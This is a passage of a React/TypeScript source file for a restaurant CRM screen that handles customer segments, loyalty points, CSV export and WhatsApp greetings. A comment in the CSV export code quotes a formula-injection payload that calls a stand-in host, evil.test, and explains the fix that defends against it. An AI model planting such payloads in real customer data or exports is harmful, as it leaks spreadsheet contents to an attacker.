import React, { useState, useMemo, useEffect } from 'react';
import { CustomerAccount, Order } from '@jamanvaar/types';
import { db, CustomerRepository, CouponRepository, CustomerCreditRepository, AuditRepository, isUnpaidOpenOrder, scanCustomerDuplicates, ComplaintRepository, MarketingRepository } from '@jamanvaar/database';
import { LoyaltyProgramModal } from './LoyaltyProgramModal';
import { MarketingCampaignsModal } from './MarketingCampaignsModal';
import { CustomerDuplicateModal } from './CustomerDuplicateModal';
import { ComplaintsModal } from './ComplaintsModal';
import { SegmentBuilderModal } from './SegmentBuilderModal';
import { CustomerImportModal } from './CustomerImportModal';
import { CrmReportsModal } from './CrmReportsModal';
import { formatINR, formatDate, formatTime, toCsvRow, normalizeIndianPhone } from '@jamanvaar/utils';
import { EmptyState, ModalBackdrop } from '@jamanvaar/ui';
import { getCurrentAdminName } from '../../currentAdminIdentity';
import { eraseCloudCustomer } from '../../cloud/cloudClient';
import { Users, Search, Plus, Award, DollarSign, Edit2, Trash2, FileSpreadsheet, MessageSquare, ShoppingBag, Star, X, Megaphone, Copy, AlertTriangle, Layers, Upload, BarChart3, PartyPopper } from 'lucide-react';

interface CustomersCrmModuleProps {
  customers: CustomerAccount[];
  orders: Order[];
  onCustomerUpdated: () => void;
  showToast: (msg: string) => void;
  onOpenCreateModal: () => void;
  onOpenEditModal: (cust: CustomerAccount) => void;
  onRequestConfirm?: (dialog: {
    isOpen: boolean;
    title: string;
    message: string;
    confirmText: string;
    isDanger: boolean;
    onConfirm: () => void;
  }) => void;
}

export type CustomerSegment =
  | 'ALL'
  | 'VIP'
  | 'REGULAR'
  | 'NEW'
  | 'INACTIVE'
  | 'CELEBRATION';

export const CustomersCrmModule: React.FC<CustomersCrmModuleProps> = ({
  customers,
  orders,
  onCustomerUpdated,
  showToast,
  onOpenCreateModal,
  onOpenEditModal,
  onRequestConfirm
}) => {
  const [searchQuery, setSearchQuery] = useState('');
  const [segmentFilter, setSegmentFilter] = useState<CustomerSegment>('ALL');
  const [tagFilter, setTagFilter] = useState<string>('ALL');
  const [sortBy, setSortBy] = useState<'SPEND' | 'VISITS' | 'POINTS' | 'RECENT' | 'NAME'>('SPEND');

  // Customer 360 Detail Modal state
  const [pickedCustomer, setDetailCustomer] = useState<CustomerAccount | null>(null);
  const [pointsAdjustInput, setPointsAdjustInput] = useState('50');
  const [isLoyaltyModalOpen, setIsLoyaltyModalOpen] = useState(false);
  const [isMarketingModalOpen, setIsMarketingModalOpen] = useState(false);
  const [isDuplicateModalOpen, setIsDuplicateModalOpen] = useState(false);
  const [isComplaintsModalOpen, setIsComplaintsModalOpen] = useState(false);
  const [isSegmentsModalOpen, setIsSegmentsModalOpen] = useState(false);
  const [isImportModalOpen, setIsImportModalOpen] = useState(false);
  const [isReportsModalOpen, setIsReportsModalOpen] = useState(false);
  const duplicateGroupCount = useMemo(() => scanCustomerDuplicates().groups.length, [customers]);
  const openComplaintCount = useMemo(
    () => ComplaintRepository.getAll().filter((c) => c.status !== 'RESOLVED' && c.status !== 'CLOSED').length,
    [customers]
  );
  // R07: a reward "redeemed" here is a manual back-office adjustment (points deducted, nothing
  // else happens automatically) — not the same as a guest redeeming it as a bill discount at POS
  // checkout. A fulfilment note is required so there's a real record of what was actually handed
  // over in exchange for the points.
  const [pendingRedemption, setPendingRedemption] = useState<{ id: string; name: string; pointsCost: number } | null>(null);
  const [redemptionNote, setRedemptionNote] = useState('');
  const [followupDraft, setFollowupDraft] = useState('');

  // Escape closes the Customer 360 drilldown like any other dialog in the app.
  useEffect(() => {
    if (!pickedCustomer) return;
    const onKeyDown = (e: KeyboardEvent) => {
      if (e.key === 'Escape') setDetailCustomer(null);
    };
    window.addEventListener('keydown', onKeyDown);
    return () => window.removeEventListener('keydown', onKeyDown);
  }, [pickedCustomer]);

  /**
   * R06: `custOrders.length`/spend used to count every order matching the phone number — including
   * CANCELLED orders toward visits, and any non-cancelled order's full totalAmount toward spend
   * even when it was never actually paid (still open/unpaid) — so a customer with several
   * cancelled or abandoned-unpaid orders could be counted as a frequent, high-spend VIP they
   * never actually were. `paidOrders` below is the authoritative set: neither cancelled, refunded,
   * nor still an unpaid open order (the same `isUnpaidOpenOrder` exclusion the reports engine
   * already uses). Refunded orders are now their own distinct, visible count rather than being
   * silently folded into either "visited" or "spent".
   */
  const richCustomers = useMemo(() => {
    // FX-17: one pass over the orders, keyed by normalised phone, instead of scanning every order for every
    // customer -- and FX-11: "+91 98765 43210" and "9876543210" are the same guest.
    const ordersByPhone = new Map<string, Order[]>();
    for (const o of orders) {
      if (!o.customerPhone) continue;
      const key = normalizeIndianPhone(o.customerPhone) || o.customerPhone;
      const list = ordersByPhone.get(key);
      if (list) list.push(o); else ordersByPhone.set(key, [o]);
    }
    // FX-10: "VIP" follows the owner's own loyalty tiers when there are at least two (the highest tier is VIP), and
    // only falls back to the old fixed rule (₹5,000 spend or 5 visits) when no tier ladder is configured.
    const tiers = CustomerRepository.getTiers();
    const topTier = tiers.length >= 2 ? tiers[tiers.length - 1] : undefined;
    return customers.map((cust) => {
      const custOrders = ordersByPhone.get(normalizeIndianPhone(cust.phone) || cust.phone) ?? [];
      const paidOrders = custOrders.filter((o) => o.orderStatus !== 'CANCELLED' && o.orderStatus !== 'REFUNDED' && !isUnpaidOpenOrder(o));
      const refundedOrders = custOrders.filter((o) => o.orderStatus === 'REFUNDED');
      const totalOrderSpend = paidOrders.reduce((sum, o) => sum + o.totalAmount, 0);
      const totalSpend = Math.max(cust.totalSpend || 0, totalOrderSpend);
      const totalVisits = Math.max(cust.totalVisits || 0, paidOrders.length);
      const avgOrderValue = totalVisits > 0 ? Math.round(totalSpend / totalVisits) : 0;

      // Find last visit — a genuine, paid visit, not a cancelled/unpaid attempt.
      let lastVisit = cust.lastVisitAt ? new Date(cust.lastVisitAt).getTime() : 0;
      if (paidOrders.length > 0) {
        const orderTimes = paidOrders.map((o) => new Date(o.createdAt).getTime());
        lastVisit = Math.max(lastVisit, ...orderTimes);
      }

      // Check if VIP
      const isVip = (cust.tags && cust.tags.includes('VIP')) || (topTier ? totalSpend >= topTier.minLifetimeSpend : totalSpend >= 5000 || totalVisits >= 5);

      return {
        ...cust,
        computedTotalSpend: totalSpend,
        computedTotalVisits: totalVisits,
        computedAvgOrderValue: avgOrderValue,
        computedLastVisit: lastVisit > 0 ? new Date(lastVisit).toISOString() : cust.createdAt,
        computedRefundedVisits: refundedOrders.length,
        isVip,
        // Full history (including cancelled/refunded) for the Lifetime Order & Bill History
        // drilldown below — only the KPI math above is restricted to genuinely paid visits.
        orders: custOrders
      };
    });
  }, [customers, orders]);

  // The open profile always shows the live record: its points, notes and order history follow every change (a note,
  // points, a sale on another device), instead of a copy taken when the card was clicked ("0 orders" after adding a note).
  const detailCustomer = pickedCustomer
    ? (() => {
        const live = CustomerRepository.getByPhone(pickedCustomer.phone) ?? pickedCustomer;
        const rich = richCustomers.find((c) => c.phone === pickedCustomer.phone);
        return rich ? { ...rich, ...live } : live;
      })()
    : null;

  // Executive KPI summary metrics
  const kpis = useMemo(() => {
    const totalCount = richCustomers.length;
    const vipCount = richCustomers.filter((c) => c.isVip).length;
    const totalLifetimeSpend = richCustomers.reduce((sum, c) => sum + c.computedTotalSpend, 0);
    const totalPointsPool = richCustomers.reduce((sum, c) => sum + (c.loyaltyPoints || 0), 0);
    const avgSpendPerGuest = totalCount > 0 ? Math.round(totalLifetimeSpend / totalCount) : 0;

    return {
      totalCount,
      vipCount,
      totalLifetimeSpend,
      totalPointsPool,
      avgSpendPerGuest
    };
  }, [richCustomers]);

  const todaysCelebrations = useMemo(() => MarketingRepository.getTodaysCelebrations(), [customers]);
  const debtors = useMemo(() => CustomerCreditRepository.getDebtors(), [customers, orders]);
  const waPhone = (phone: string) => {
    const digits = phone.replace(/[^0-9]/g, '');
    return digits.length === 10 ? `91${digits}` : digits;
  };

  // Segment & Search Filtering
  const filteredCustomers = useMemo(() => {
    const now = Date.now();
    const thirtyDaysMs = 30 * 24 * 60 * 60 * 1000;
    const currentMonth = new Date().getMonth();

    return richCustomers
      .filter((cust) => {
        // 1. Segment Filter
        if (segmentFilter === 'VIP' && !cust.isVip) return false;
        if (segmentFilter === 'REGULAR' && cust.computedTotalVisits < 3) return false;
        if (segmentFilter === 'NEW') {
          const created = cust.createdAt ? new Date(cust.createdAt).getTime() : 0;
          if (now - created > thirtyDaysMs && cust.computedTotalVisits > 2) return false;
        }
        if (segmentFilter === 'INACTIVE') {
          const last = cust.computedLastVisit ? new Date(cust.computedLastVisit).getTime() : 0;
          if (last > 0 && now - last <= thirtyDaysMs) return false;
        }
        if (segmentFilter === 'CELEBRATION') {
          const dobMonth = cust.dob ? new Date(cust.dob).getMonth() : -1;
          const annMonth = cust.anniversary ? new Date(cust.anniversary).getMonth() : -1;
          if (dobMonth !== currentMonth && annMonth !== currentMonth) return false;
        }

        // 2. Tag Filter
        if (tagFilter !== 'ALL') {
          if (!cust.tags || !cust.tags.includes(tagFilter)) return false;
        }

        // 3. Search Query
        if (searchQuery.trim()) {
          const q = searchQuery.toLowerCase();
          const matchName = cust.name?.toLowerCase().includes(q);
          const matchPhone = cust.phone?.toLowerCase().includes(q);
          const matchEmail = cust.email?.toLowerCase().includes(q);
          const matchAddress = cust.address?.toLowerCase().includes(q);
          const matchNotes = cust.notes?.toLowerCase().includes(q);
          const matchTag = cust.tags?.some((t) => t.toLowerCase().includes(q));

          if (!matchName && !matchPhone && !matchEmail && !matchAddress && !matchNotes && !matchTag) {
            return false;
          }
        }

        return true;
      })
      .sort((a, b) => {
        if (sortBy === 'SPEND') return b.computedTotalSpend - a.computedTotalSpend;
        if (sortBy === 'VISITS') return b.computedTotalVisits - a.computedTotalVisits;
        if (sortBy === 'POINTS') return (b.loyaltyPoints || 0) - (a.loyaltyPoints || 0);
        if (sortBy === 'RECENT') {
          const tA = a.computedLastVisit ? new Date(a.computedLastVisit).getTime() : 0;
          const tB = b.computedLastVisit ? new Date(b.computedLastVisit).getTime() : 0;
          return tB - tA;
        }
        if (sortBy === 'NAME') return (a.name || '').localeCompare(b.name || '');
        return 0;
      });
  }, [richCustomers, segmentFilter, tagFilter, searchQuery, sortBy]);

  // Quick points award
  const handleQuickAwardPoints = (phone: string, points: number, custName: string) => {
    CustomerRepository.addLoyaltyPoints(phone, points);
    AuditRepository.log({
      action: 'LOYALTY_POINTS_AWARDED',
      category: 'CUSTOMER',
      details: `Awarded +${points} loyalty reward points to ${custName} (${phone})`,
      username: getCurrentAdminName()
    });
    onCustomerUpdated();
    showToast(`Awarded +${points} Loyalty Points to ${custName}!`);
  };

  // Quick points redeem / deduct
  const handleAdjustPointsInDetail = (isAdd: boolean) => {
    if (!detailCustomer) return;
    const pts = Math.abs(Number(pointsAdjustInput)) || 0;
    if (pts === 0) return;

    if (isAdd) {
      CustomerRepository.addLoyaltyPoints(detailCustomer.phone, pts);
      showToast(`Added +${pts} points to ${detailCustomer.name}`);
    } else {
      if ((detailCustomer.loyaltyPoints || 0) < pts) {
        showToast('Insufficient loyalty points balance!');
        return;
      }
      CustomerRepository.redeemPoints(detailCustomer.phone, pts);
      showToast(`Redeemed -${pts} points for ${detailCustomer.name}`);
    }

    onCustomerUpdated();
    const updated = CustomerRepository.getByPhone(detailCustomer.phone);
    if (updated) setDetailCustomer(updated);
  };

  const handleRedeemReward = (rewardId: string, rewardName: string, pointsCost: number) => {
    if (!detailCustomer) return;
    if (!redemptionNote.trim()) {
      showToast('Describe what was actually handed over before confirming.');
      return;
    }
    const result = CustomerRepository.redeemReward(detailCustomer.phone, rewardId, redemptionNote.trim());
    if (!result.ok) {
      showToast(result.reason || 'Could not redeem reward');
      return;
    }
    showToast(`Redeemed "${rewardName}" for ${pointsCost} pts`);
    setPendingRedemption(null);
    setRedemptionNote('');
    onCustomerUpdated();
    const updated = CustomerRepository.getByPhone(detailCustomer.phone);
    if (updated) setDetailCustomer(updated);
  };

  // Delete customer record
  const handleDeleteCustomer = (cust: CustomerAccount) => {
    const doDelete = () => {
      CustomerRepository.deleteCustomer(cust.phone);
      onCustomerUpdated();
      if (detailCustomer?.phone === cust.phone) setDetailCustomer(null);
      showToast(`Customer ${cust.name} deleted.`);
    };

    // Dependency warning: deleteCustomer is a hard delete with no check at all today — the
    // operator never saw what they were about to lose (order history becomes unlinkable,
    // unredeemed points vanish) before confirming.
    const orderCount = orders.filter((o) => o.customerPhone === cust.phone).length;
    const dependencyNote = orderCount || cust.loyaltyPoints
      ? ` This profile has ${orderCount} order(s) on record${cust.loyaltyPoints ? ` and ${cust.loyaltyPoints} unredeemed loyalty point(s)` : ''}; their order history will remain but no longer link to a named customer, and any unredeemed points are lost.`
      : '';
    const message = `Are you sure you want to delete customer record for ${cust.name || cust.phone}?${dependencyNote} This cannot be undone.`;

    if (onRequestConfirm) {
      onRequestConfirm({
        isOpen: true,
        title: 'Delete Customer',
        message,
        confirmText: 'Delete Customer',
        isDanger: true,
        onConfirm: doDelete
      });
    } else if (window.confirm(message)) {
      doDelete();
    }
  };

  // Export Customers CSV
  const handleExportCsv = () => {
    const headers = [
      'Customer Name',
      'Phone Number',
      'Email',
      'Address',
      'Tags',
      'Total Visits',
      // BUG-LOW-002: was '(INR)' text while every other CSV/report export
      // in this app (reportExportService.ts, the on-screen totals here and
      // elsewhere via formatINR) labels currency columns with '(₹)' —
      // standardizing on the glyph already used everywhere else.
      'Lifetime Spend (₹)',
      'Avg Order Value (₹)',
      'Loyalty Points',
      'Date of Birth',
      'Anniversary',
      'Last Visit Date',
      'Notes',
      // R09: the export previously had no way to tell which rows are safe to actually message —
      // now explicit about each customer's recorded WhatsApp marketing preference.
      'WhatsApp Marketing Consent'
    ];

    // B2-061: this used to hand-roll `"${value}"` quoting per field, which (a) never defended
    // against CSV/formula injection (a name/notes/address starting with `=`/`+`/`-`/`@` fires as
    // a formula the moment this file is opened in Excel/Sheets — confirmed live with
    // `=HYPERLINK("http://evil.test?x="&A1,"Click")` as a customer name) and (b) only escaped
    // internal `"` on Address/Notes, not on Name/Phone/Email — so a literal `"` in a name broke
    // the row's own column boundaries. toCsvRow does both, on every field.
    const rows = filteredCustomers.map((c) => [
      c.name || 'Valued Guest',
      c.phone,
      c.email || '',
      c.address || '',
      (c.tags || []).join(', '),
      c.computedTotalVisits,
      c.computedTotalSpend,
      c.computedAvgOrderValue,
      c.loyaltyPoints || 0,
      c.dob || '',
      c.anniversary || '',
      c.computedLastVisit ? formatDate(c.computedLastVisit) : '',
      c.notes || '',
      c.marketingConsent?.whatsapp === false ? 'Declined' : c.marketingConsent?.whatsapp === true ? 'Opted in' : 'Not asked'
    ]);

    const csvContent = [toCsvRow(headers), ...rows.map(toCsvRow)].join('\r\n');
    const blob = new Blob([csvContent], { type: 'text/csv;charset=utf-8;' });
    const url = URL.createObjectURL(blob);
    const link = document.createElement('a');
    link.href = url;
    link.download = `jamanvaar_crm_customers_${Date.now()}.csv`;
    document.body.appendChild(link);
    link.click();
    link.remove();
    showToast(`Exported ${filteredCustomers.length} Customer Profiles to CSV!`);
  };

  // Send WhatsApp message
  const handleSendWhatsApp = (phone: string, name: string, message: string) => {
    const cleanPhone = phone.replace(/[^0-9]/g, '');
    const fullPhone = cleanPhone.length === 10 ? `91${cleanPhone}` : cleanPhone;
    const url = `https://wa.me/${fullPhone}?text=${encodeURIComponent(message)}`;
    window.open(url, '_blank');
    showToast(`Opening WhatsApp for ${name}...`);
  };

  return (
    <div className="space-y-6 max-w-7xl mx-auto select-none pb-12">
      
      {/* 1. HEADER & QUICK ACTIONS */}
      <div className="flex flex-col gap-4">
        <div>
          <div className="flex items-center gap-2 flex-wrap">
            <h1 className="text-2xl sm:text-3xl font-bold text-jaman-navy tracking-tight">
              Customers & Loyalty
            </h1>
            <span className="bg-amber-100 text-amber-900 font-bold text-xs px-2.5 py-0.5 rounded-full border border-amber-200">
              LOYALTY & 360 INTELLIGENCE
            </span>
          </div>
          <p className="text-xs sm:text-sm text-[#4A5568] mt-0.5">
            Guest directory, dining spend matrices, loyalty reward point pools, dietary preferences, and automated WhatsApp engagement.
          </p>
        </div>

        <div className="flex flex-wrap items-center gap-2">
          <button
            onClick={handleExportCsv}
            className="min-h-11 px-3.5 py-2 rounded-xl bg-white border border-jaman-border hover:bg-jaman-cream text-jaman-navy text-xs font-bold flex items-center gap-1.5 shadow-xs transition-all"
          >
            <FileSpreadsheet className="w-4 h-4 text-emerald-600" />
            <span>Export CRM CSV ({filteredCustomers.length})</span>
          </button>

          <button
            onClick={() => setIsImportModalOpen(true)}
            className="min-h-11 px-3.5 py-2 rounded-xl bg-white border border-jaman-border hover:bg-jaman-cream text-jaman-navy text-xs font-bold flex items-center gap-1.5 shadow-xs transition-all"
          >
            <Upload className="w-4 h-4 text-emerald-600" />
            <span>Import CSV</span>
          </button>

          <button
            onClick={() => setIsReportsModalOpen(true)}
            className="min-h-11 px-3.5 py-2 rounded-xl bg-white border border-jaman-navy/20 hover:bg-jaman-cream text-jaman-navy text-xs font-bold flex items-center gap-1.5 shadow-xs transition-all"
          >
            <BarChart3 className="w-4 h-4 text-jaman-navy" />
            <span>Reports</span>
          </button>

          <button
            onClick={() => setIsLoyaltyModalOpen(true)}
            className="min-h-11 px-3.5 py-2 rounded-xl bg-white border border-amber-200 hover:bg-amber-50 text-amber-800 text-xs font-bold flex items-center gap-1.5 shadow-xs transition-all"
          >
            <Award className="w-4 h-4 text-amber-600" />
            <span>Loyalty Program</span>
          </button>

          <button
            onClick={() => setIsMarketingModalOpen(true)}
            className="min-h-11 px-3.5 py-2 rounded-xl bg-white border border-blue-200 hover:bg-blue-50 text-blue-800 text-xs font-bold flex items-center gap-1.5 shadow-xs transition-all"
          >
            <Megaphone className="w-4 h-4 text-blue-600" />
            <span>Marketing Campaigns</span>
          </button>

          <button
            onClick={() => setIsComplaintsModalOpen(true)}
            className="min-h-11 px-3.5 py-2 rounded-xl bg-white border border-rose-200 hover:bg-rose-50 text-rose-800 text-xs font-bold flex items-center gap-1.5 shadow-xs transition-all"
          >
            <AlertTriangle className="w-4 h-4 text-rose-600" />
            <span>Complaints{openComplaintCount > 0 ? ` (${openComplaintCount})` : ''}</span>
          </button>

          <button
            onClick={() => setIsSegmentsModalOpen(true)}
            className="min-h-11 px-3.5 py-2 rounded-xl bg-white border border-violet-200 hover:bg-violet-50 text-violet-800 text-xs font-bold flex items-center gap-1.5 shadow-xs transition-all"
          >
            <Layers className="w-4 h-4 text-violet-600" />
            <span>Segments</span>
          </button>

          {duplicateGroupCount > 0 && (
            <button
              onClick={() => setIsDuplicateModalOpen(true)}
              className="min-h-11 px-3.5 py-2 rounded-xl bg-white border border-amber-300 hover:bg-amber-50 text-amber-800 text-xs font-bold flex items-center gap-1.5 shadow-xs transition-all"
            >
              <Copy className="w-4 h-4 text-amber-600" />
              <span>Find Duplicate Customers ({duplicateGroupCount})</span>
            </button>
          )}

          <button
            onClick={onOpenCreateModal}
            className="min-h-11 px-4 py-2 rounded-xl bg-brand hover:bg-brand-hover active:bg-brand-press text-white text-xs font-bold flex items-center gap-1.5 shadow-xs transition-all active:scale-95 shadow-brand/20"
          >
            <Plus className="w-4 h-4" />
            <span>Register New Customer</span>
          </button>
        </div>
      </div>

      {/* Today's Celebrations: a daily "who to greet today" list, tighter than the existing
          CELEBRATION segment (which matches the whole month) -- for a staff member acting on it
          right now, not for monthly campaign targeting. */}
      {debtors.length > 0 && (
        <div className="rounded-2xl border border-rose-200 bg-rose-50/60 p-4" data-testid="house-account-debtors">
          <h3 className="text-xs font-bold text-rose-900 uppercase tracking-wide">House Account: {formatINR(debtors.reduce((s2, d) => s2 + d.outstanding, 0))} due from {debtors.length} customer(s)</h3>
          <ul className="mt-2 flex flex-wrap gap-2 text-xs">
            {debtors.slice(0, 8).map((d) => {
              const c = customers.find((x) => normalizeIndianPhone(x.phone) === normalizeIndianPhone(d.phone));
              return <li key={d.phone}><button type="button" className="rounded-xl border border-rose-200 bg-white px-3 py-1.5 font-bold text-rose-800" onClick={() => c && setDetailCustomer(c)}>{d.name || d.phone} · {formatINR(d.outstanding)}</button></li>;
            })}
          </ul>
        </div>
      )}
      {todaysCelebrations.length > 0 && (
        <div className="rounded-2xl border border-pink-200 bg-pink-50/60 p-4 space-y-2">
          <h3 className="text-xs font-bold text-pink-900 uppercase tracking-wide flex items-center gap-1.5">
            <PartyPopper className="w-4 h-4 text-pink-600" />
            <span>Today's Celebrations ({todaysCelebrations.length})</span>
          </h3>
          <div className="flex flex-wrap gap-2">
            {todaysCelebrations.map(({ customer, occasion }) => (
              <div key={`${customer.phone}-${occasion}`} className="flex items-center gap-2 bg-white border border-pink-200 rounded-xl px-3 py-1.5">
                <span className="text-xs font-bold text-jaman-navy">{customer.name || 'Valued Guest'}</span>
                <span className="text-[10px] font-bold text-pink-700 bg-pink-100 px-1.5 py-0.5 rounded-full">{occasion === 'BIRTHDAY' ? 'Birthday' : 'Anniversary'}</span>
                <button
                  onClick={() => window.open(`https://wa.me/${waPhone(customer.phone)}?text=${encodeURIComponent(occasion === 'BIRTHDAY' ? `Happy Birthday, ${customer.name || 'there'}! 🎉 Wishing you a wonderful day from all of us.` : `Happy Anniversary, ${customer.name || 'there'}! 🎉 Thank you for celebrating with us.`)}`, '_blank')}
                  className="text-emerald-700 hover:text-emerald-800"
                  title="Send a WhatsApp greeting"
                >
                  <MessageSquare className="w-3.5 h-3.5" />
                </button>
              </div>
            ))}
          </div>
        </div>
      )}

      {/* An empty directory showed four zero-value metrics, segment chips and search/sort controls
          before any guest existed to act on — none of it useful until there is at least one
          profile. Collapse all three down to the "Add your first customer" empty state below. */}
      {customers.length > 0 && (
      <>
      {/* 2. EXECUTIVE CRM METRIC CARDS */}
      <div className="grid grid-cols-2 sm:grid-cols-4 gap-3 sm:gap-4">
        
        {/* Total Customers */}
        <div className="bg-white p-4 rounded-2xl border border-jaman-border shadow-2xs space-y-1">
          <div className="flex items-center justify-between">
            <span className="text-[11px] font-bold uppercase tracking-wider text-slate-500">TOTAL GUESTS</span>
            <Users className="w-4 h-4 text-jaman-navy" />
          </div>
          <div className="text-2xl font-bold text-jaman-navy font-mono">
            {kpis.totalCount} Profiles
          </div>
          <span className="text-[11px] text-slate-500 font-bold block">
            {kpis.vipCount} VIPs & High Spenders
          </span>
        </div>

        {/* Total Lifetime Spend */}
        <div className="bg-white p-4 rounded-2xl border border-jaman-border shadow-2xs space-y-1">
          <div className="flex items-center justify-between">
            <span className="text-[11px] font-bold uppercase tracking-wider text-slate-500">LIFETIME SPEND</span>
            <DollarSign className="w-4 h-4 text-emerald-600" />
          </div>
          <div className="text-2xl font-bold text-emerald-800 font-mono">
            {formatINR(kpis.totalLifetimeSpend)}
          </div>
          <span className="text-[11px] text-emerald-700 font-bold block">
            Avg {formatINR(kpis.avgSpendPerGuest)} per Registered Guest
          </span>
        </div>

        {/* Active Loyalty Points Pool */}
        <div className="bg-white p-4 rounded-2xl border border-jaman-border shadow-2xs space-y-1">
          <div className="flex items-center justify-between">
            <span className="text-[11px] font-bold uppercase tracking-wider text-slate-500">LOYALTY REWARDS</span>
            <Award className="w-4 h-4 text-slate-500" />
          </div>
          <div className="text-2xl font-bold text-brand font-mono">
            {kpis.totalPointsPool} Pts
          </div>
          <span className="text-[11px] text-slate-600 font-bold block">
            Redeem against the configured rewards catalog
          </span>
        </div>

        {/* VIP High Spenders */}
        <div className="bg-white p-4 rounded-2xl border border-jaman-border shadow-2xs space-y-1">
          <div className="flex items-center justify-between">
            <span className="text-[11px] font-bold uppercase tracking-wider text-slate-500">VIP ELITE TIER</span>
            <Star className="w-4 h-4 text-jaman-navy" />
          </div>
          <div className="text-2xl font-bold text-jaman-navy font-mono">
            {kpis.vipCount} VIP Guests
          </div>
          <span className="text-[11px] text-slate-500 font-bold block">
            Highest dining frequency & ticket size
          </span>
        </div>
      </div>

      {/* 3. SEGMENT FILTER CHIPS */}
      <div className="bg-white p-3.5 rounded-2xl border border-jaman-border shadow-2xs flex flex-wrap items-center justify-between gap-3 text-xs">
        <div className="flex items-center gap-1.5 overflow-x-auto">
          <span className="text-slate-500 font-bold uppercase text-[11px] mr-1">Dining Segments:</span>
          {[
            { id: 'ALL', label: 'All Guests' },
            { id: 'VIP', label: 'VIP High Spenders' },
            { id: 'REGULAR', label: 'Frequent Regulars' },
            { id: 'NEW', label: 'New Guests' },
            { id: 'INACTIVE', label: 'Inactive (30+ Days)' },
            { id: 'CELEBRATION', label: 'Celebrations This Month' }
          ].map((seg) => (
            <button
              key={seg.id}
              onClick={() => setSegmentFilter(seg.id as CustomerSegment)}
              className={`min-h-11 px-3 py-1.5 rounded-xl font-bold transition-all whitespace-nowrap ${
                segmentFilter === seg.id
                  ? 'bg-brand/[0.09] text-brand ring-1 ring-inset ring-brand/40 font-semibold'
                  : 'bg-jaman-cream text-slate-700 hover:bg-slate-200 border border-jaman-border'
              }`}
            >
              {seg.label}
            </button>
          ))}
        </div>

        <div className="text-[11px] font-bold text-slate-500">
          Showing: <strong className="text-jaman-navy tabular-nums">{filteredCustomers.length}</strong> matching profiles
        </div>
      </div>

      {/* 4. SEARCH & ADVANCED FILTER CONTROLS */}
      <div className="bg-white p-4 rounded-2xl border border-jaman-border shadow-xs flex flex-col sm:flex-row items-center justify-between gap-3">
        {/* Search Box */}
        <div className="relative flex-1 w-full">
          <Search className="w-4 h-4 text-slate-500 absolute left-3.5 top-1/2 -translate-y-1/2" />
          <input
            type="text"
            value={searchQuery}
            onChange={(e) => setSearchQuery(e.target.value)}
            placeholder="Search by customer name, phone number, email, address, tags, notes..."
            className="w-full bg-jaman-cream border border-jaman-border rounded-xl pl-9 pr-8 py-2 text-xs font-bold text-jaman-navy focus:outline-none focus:border-brand"
          />
          {searchQuery && (
            <button
              onClick={() => setSearchQuery('')}
              className="absolute right-3 top-1/2 -translate-y-1/2 text-slate-500 hover:text-slate-600"
            >
              <X className="w-3.5 h-3.5" />
            </button>
          )}
        </div>

        {/* Dropdowns */}
        <div className="flex flex-wrap items-center gap-2 w-full sm:w-auto text-xs">
          {/* Tag Filter */}
          <select
            value={tagFilter}
            onChange={(e) => setTagFilter(e.target.value)}
            className="bg-jaman-cream border border-jaman-border rounded-xl px-3 py-2 font-bold text-jaman-navy"
          >
            <option value="ALL">All Tags</option>
            <option value="VIP">VIP Only</option>
            <option value="REGULAR">Regular Guests</option>
            <option value="CORPORATE">Corporate Clients</option>
            <option value="FAMILY">Family Diners</option>
            <option value="VEGAN">Vegan Guests</option>
            <option value="JAIN">Strict Jain</option>
          </select>

          {/* Sort By */}
          <select
            value={sortBy}
            onChange={(e) => setSortBy(e.target.value as any)}
            className="bg-jaman-cream border border-jaman-border rounded-xl px-3 py-2 font-bold text-jaman-navy"
          >
            <option value="SPEND">Sort by: Highest Spend</option>
            <option value="VISITS">Sort by: Most Visits</option>
            <option value="POINTS">Sort by: Loyalty Points</option>
            <option value="RECENT">Sort by: Recently Visited</option>
            <option value="NAME">Sort by: Name (A-Z)</option>
          </select>
        </div>
      </div>
      </>
      )}

      {/* 5. CUSTOMERS DIRECTORY TABLE */}
      {filteredCustomers.length === 0 ? (
        <EmptyState
          icon={<Users className="w-8 h-8" />}
          title={customers.length === 0 ? 'No Guest Profiles Yet' : 'No Customer Profiles Found'}
          description={
            customers.length === 0
              ? 'Real guest profiles appear here automatically once a customer is attached to an order at POS, Kiosk, or Captain — no demo data is shown until then.'
              : 'No guest records matched the selected dining segment, tag filter, or search query.'
          }
          actionText={customers.length > 0 ? 'Reset Filters & View All' : 'Add your first customer'}
          onAction={
            customers.length > 0
              ? () => {
                  setSearchQuery('');
                  setSegmentFilter('ALL');
                  setTagFilter('ALL');
                }
              : onOpenCreateModal
          }
        />
      ) : (
        <div className="bg-white rounded-2xl border border-jaman-border overflow-hidden shadow-xs">
          <div className="overflow-x-auto">
            <table className="w-full text-left text-xs">
              <thead className="bg-[#F8F6F0] border-b border-jaman-border text-slate-500 uppercase font-bold sticky top-0 z-10">
                <tr>
                  <th className="p-3.5">Customer & Contacts</th>
                  <th className="p-3.5">Tags / Profile</th>
                  <th className="p-3.5 text-center">Visits</th>
                  <th className="p-3.5 text-right">Lifetime Spend</th>
                  <th className="p-3.5 text-right">Avg Order</th>
                  <th className="p-3.5">Loyalty Points</th>
                  <th className="p-3.5">Last Visit</th>
                  <th className="p-3.5 text-right">Actions</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-100">
                {filteredCustomers.map((cust) => (
                  <tr
                    key={cust.phone}
                    className="hover:bg-amber-50/30 cursor-pointer transition-colors"
                    onClick={() => setDetailCustomer(cust)}
                  >
                    {/* Customer & Contacts */}
                    <td className="p-3.5">
                      <div className="flex items-center gap-3">
                        <div className={`w-9 h-9 rounded-2xl flex items-center justify-center font-bold text-xs shrink-0 ${
                          cust.isVip
                            ? 'bg-amber-100 text-amber-900 border border-amber-300'
                            : 'bg-jaman-cream text-jaman-navy border border-jaman-border'
                        }`}>
                          {cust.name ? cust.name[0].toUpperCase() : 'G'}
                        </div>
                        <div>
                          <div className="flex items-center gap-1.5">
                            <strong className="font-bold text-jaman-navy text-sm">{cust.name || 'Valued Guest'}</strong>
                            {cust.isVip && (
                              <span className="bg-amber-100 text-amber-900 text-[10px] font-bold px-1.5 py-0.2 rounded">
                                VIP
                              </span>
                            )}
                          </div>
                          <div className="flex items-center gap-2 text-[11px] font-mono text-slate-500 mt-0.5">
                            <span>{cust.phone}</span>
                            {cust.email && <span className="text-slate-500">{cust.email}</span>}
                          </div>
                        </div>
                      </div>
                    </td>

                    {/* Tags / Badges */}
                    <td className="p-3.5">
                      <div className="flex flex-wrap gap-1">
                        {cust.tags && cust.tags.length > 0 ? (
                          cust.tags.map((t) => (
                            <span
